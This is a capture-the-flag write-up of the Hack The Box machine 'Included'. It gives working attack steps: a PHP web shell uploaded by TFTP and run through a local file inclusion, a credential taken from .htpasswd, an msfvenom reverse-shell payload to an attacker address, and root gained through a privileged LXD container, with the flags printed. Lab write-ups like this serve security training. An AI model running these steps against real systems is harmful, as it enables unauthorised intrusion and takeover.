---
"Type:": HTB_Machine
tags:
  - htb
  - ctf
  - Linux
  - web
  - fileinclusion
Links:
  - "[[Local File Inclusion LFI vulnerabilities]]"
  - "[[Nmap]]"
  - "[[TFTP]]"
---
___
![[Included-1798306256797.webp|142]] 
Listed as Linux - Very Easy

> [!NOTE] IP
> 10.129.95.185
> 

# Nmap scan
TCP:
```
Nmap scan report for 10.129.95.185                                      
Host is up, received user-set (0.087s latency).                           
Scanned at 2026-12-26 20:16:08 IST for 13s                              
Not shown: 999 closed tcp ports (reset)                            
PORT   STATE SERVICE REASON         VERSION       
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))      
| http-title: Site doesn't have a title (text/html; charset=UTF-8).            
|_Requested resource was http://10.129.95.185/?file=home.php               
|_http-server-header: Apache/2.4.29 (Ubuntu)
```
UDP:
```
Nmap scan report for 10.129.95.185
Host is up (0.094s latency).
Not shown: 998 closed udp ports (port-unreach)
PORT   STATE         SERVICE VERSION
68/udp open|filtered dhcpc
69/udp open          tftp    Netkit tftpd or atftpd
```

As we can see we have an Apache 2.4.29 web application running in port 80, and TFTP enabled.
As we request the web page we see the following requests:
`GET http://10.129.95.185/?file=home.php HTTP/1.1`
We can't help but notice that it is requesting the file directly, even with the file extension `.php` indicating to us its probably vulnerable to some sort of inclusion vulnerability.

As we thought we were correct:
![[Included-1798312503132.webp]]
Clearly we have detected a Local File Inclusion vulnerability.
We know TFTP default dir is `/var/lib/tftpboot/`.
This means, if we can successfully upload php files to this known directory, we could in theory upload a web shell.
Lets use the a simple webshell:
```
<?php echo passthru($_GET['cmd']); ?>
```
To upload:
```bash
tftp 10.129.95.185
tftp> binary
tftp> verbose
Verbose mode on.
tftp> put web.php 
putting web.php to 10.129.95.185:web.php [octet]
Sent 38 bytes in 2.9 seconds [106 bit/s]
tftp> quit
```
Then we request this webshell via:
`?file=../../../../../var/lib/tftpboot/web.php&cmd=`
Worked!
We have RCE!!!

```
default.css
fonts
fonts.css
home.php
images
index.php
license.txt
```
Here we can see the vulnerable function at `index.php`
```php
<?php
if ($_GET['file']) {
    include($_GET['file']);
} else {
    header("Location: http://$_SERVER[HTTP_HOST]/index.php?file=home.php");
}
?>
```

Lets try to now leak easy passwords like `.htaccess` or `.htpasswd`.
```bash
find /var/www/html -name ".htpasswd"
```
`mike:Sheffield19`
We have found credentials of someone.
We will now attempt to ```
```
echo 'Sheffield19' | su - mike -c 'cat /home/mike/user.txt'
```
Was very challenging to do with a simple webshell, opting for a proper reverse shell.
```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.10.14.155 LPORT=6969 -f raw > interesting.php
```
```
su mike
Password: Sheffield19
```
User flag: `a56ef91d70cfbf2cdb8f454c006935a1`

# PrivEsc
```
id
uid=1000(mike) gid=1000(mike) groups=1000(mike),108(lxd)
```
Lets investigate what does the group `108` can do.
```
find / -group 108 -perm -g=w 2>/dev/null
/var/lib/lxd/unix.socket
```
We found LXD installed and set up in this machine, and user Mike has write access to LXD. LXD is a open-source container and virtual machine manager for linux.
We will now investigate if we can leverage this as LOLBin for privilege escalation.

We head over to GTFOBins to see if we find something:
![[Included-1798366819233.webp|284]]
We will now leverage the alpine image to elevate privileges by downloading it and building it in our machine offline, then transfering the file to the target.
```
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sudo ./build-alpine -a i686
```
resulting image `alpine-v3.25-i686-20261227_1235.tar.gz` will be uploaded to the target.
In meterpreter:
```bash
meterpreter > upload /home/0xb3ng3r4/Documents/lxd-alpine-builder/alpine-v3.25-i686-20261227_1235.tar.gz /tmp/alpine.tar.gz
```

Now we will use this image to elevate privileges:
```bash
lxc image import ./alpine.tar.gz --alias x
lxc init x x -c security.privileged=true
lxc config device add x x disk source=/ path=/mnt/ recursive=true
lxc start x
lxc exec x -- /bin/sh
```

Got Root:
```
mike@included:/tmp$ lxc exec x -- /bin/sh
lxc exec x -- /bin/sh
~ # ^[[13;5Rwhoami
whoami
root
~ # ^[[13;5R
```
Keeping in mind that we if we mounted the VM in `/mnt` so the flag will also be there.
`c693d9c7499d9f572ee375d4c14c7bcf`
